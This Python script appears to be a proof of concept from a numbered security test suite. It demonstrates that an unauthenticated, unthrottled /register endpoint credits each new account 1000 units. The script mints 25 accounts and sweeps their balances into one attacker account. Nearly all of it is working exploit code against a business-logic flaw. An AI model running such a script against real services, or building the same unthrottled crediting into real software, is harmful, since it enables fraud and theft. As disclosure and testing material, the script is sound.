#!/usr/bin/env python3
"""FLAW: /register is unauthenticated, unthrottled and credits every new account 1000,
so an attacker can mint unbounded funds and sweep them into one account."""
from _common import banner, register, balance, transfer, verdict

banner("07 - Unlimited free value creation via unthrottled registration",
       "/register mints 1000 per call with no rate limit, identity check or funding source")

ACCOUNTS = 25

treasury, tre_h = register("treasury")
print(f"\n  attacker treasury account {treasury}: {balance(treasury, tre_h)}")
print(f"  registering {ACCOUNTS} throwaway users, each credited 1000 from nowhere...")

minted = []
for _ in range(ACCOUNTS):
    aid, h = register("mint")
    minted.append((aid, h))

print(f"  minted {len(minted) * 1000} units across {len(minted)} accounts")
print(f"  sweeping every balance into account {treasury}")
for aid, h in minted:
    transfer(aid, treasury, 1000, h)

final = balance(treasury, tre_h)
print(f"\n  treasury account {treasury}: 1000 -> {final}")

verdict(final == 1000 + ACCOUNTS * 1000,
        f"created {ACCOUNTS * 1000} units of value from nothing and consolidated it; "
        f"the loop is bounded only by how long the attacker cares to run it")
